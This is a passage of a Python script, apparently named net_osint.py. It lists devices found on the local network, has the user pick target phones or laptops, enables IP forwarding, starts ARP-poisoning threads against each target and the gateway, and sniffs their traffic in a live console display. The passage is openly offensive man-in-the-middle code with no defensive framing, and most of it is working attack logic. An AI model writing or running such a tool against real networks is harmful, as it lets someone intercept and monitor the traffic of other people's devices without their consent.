    hosts.sort(key=lambda h: int(h["ip"].split(".")[-1]))
    if not hosts:
        console.print("[red]No hosts found.[/red]"); sys.exit(1)

    console.print()
    print_hosts_table(hosts, local_ip, gateway)

    console.print("[bold]Select target(s):[/bold]")
    console.print("  [dim]Pick a phone/laptop. Multiple targets: 2,3[/dim]\n")

    valid = {str(i): h for i, h in enumerate(hosts, 1)}
    while True:
        raw    = Prompt.ask("  [green]Target(s)[/green]").strip()
        parts  = [x.strip() for x in raw.split(",") if x.strip()]
        chosen = []; bad = False
        for sel in parts:
            if sel not in valid:
                console.print(f"  [red]'{sel}' not valid.[/red]"); bad=True; break
            h = valid[sel]
            if h["ip"] == local_ip:
                console.print("  [red]Cannot target yourself.[/red]"); bad=True; break
            chosen.append(h)
        if not bad and chosen: break

    target_ips = {h["ip"] for h in chosen}
    console.print(f"\n[bold green]  Targets locked:[/bold green]")
    for h in chosen:
        console.print(f"   -> [cyan]{h['ip']}[/cyan]  "
                      f"{h.get('emoji','')} [white]{h['vendor']}[/white]  "
                      f"[dim]{h['device_type']}  {h['mac']}[/dim]")

    enable_ip_forwarding()
    console.print("\n  [dim]IP forwarding ON.[/dim]")

    for h in chosen:
        threading.Thread(target=arp_spoof_loop,
                         args=(h["ip"], gateway, args.iface), daemon=True).start()

    time.sleep(2)
    console.print("  [green]ARP poisoning active.[/green]")
    console.print("  [dim]Use the target device — browse, stream, anything.[/dim]\n")

    start_time = time.time()
    threading.Thread(
        target=lambda: sniff(
            iface=args.iface,
            prn=lambda pkt: packet_callback(pkt, target_ips, local_ip),
            store=False, filter="ip"),
        daemon=True).start()

    with Live(build_combined(target_ips, start_time),
              refresh_per_second=0.5, screen=False) as live:
        try:
            while True:
                time.sleep(2)
                live.update(build_combined(target_ips, start_time))
        except KeyboardInterrupt:
            console.print("\n[bold red]  Stopping...[/bold red]")

    arp_stop_event.set()
    time.sleep(3)
    disable_ip_forwarding()
    console.print("[bold green]  Done. ARP tables restored.[/bold green]")

if __name__ == "__main__":
    import os
    if os.geteuid() != 0:
        print("[!] sudo python3 net_osint.py"); sys.exit(1)
    main()
